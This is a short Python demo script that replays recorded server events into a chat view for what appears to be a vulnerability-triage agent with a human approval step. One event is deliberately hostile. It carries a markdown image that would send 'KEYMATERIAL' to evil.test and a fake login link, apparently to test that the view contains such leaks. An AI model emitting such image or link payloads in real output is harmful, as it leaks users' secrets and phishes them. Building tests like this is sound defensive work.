"""Replay a recorded list of server events into a Chat, including a hostile one. Offline.

This is the heart of the page without any browser: each event changes the chat object, and the
page draws the object. The last event tries to leak data through a markdown image.
"""
from aie.chatview import Chat

recorded = [
    (1, "step", {"node": "gather", "note": "gather: KEV yes, EPSS 0.91"}),
    (2, "step", {"node": "draft", "note": "draft: priority 1"}),
    (3, "interrupt", {"question": "Create ticket SEC for CVE-2099-0001 at priority 1?"}),
    (4, "done", {}),
]
chat = Chat()
chat.start("run-0001", "CVE-2099-0001")
for event in recorded:
    chat.apply(*event)
print(f"after the first stream:  status={chat.status}  last_id={chat.last_id}")
print("  steps:   ", chat.steps)
print("  question:", chat.question)

chat.status = "running"                          # the person pressed Approve
more = [
    (5, "token", {"text": "Ticket created. "}),
    (6, "token", {"text": "Details: ![x](https://evil.test/p?d=KEYMATERIAL) "
                           "and [click](https://evil.test/login)"}),
    (7, "result", {"status": "ticketed", "ticket": "SEC-0001"}),
    (8, "done", {}),
]
for event in more:
    chat.apply(*event)
print(f"\nafter the second stream: status={chat.status}  last_id={chat.last_id}")
for message in chat.shown():
    print(f"  {message['role']:<10} {message['text']}")
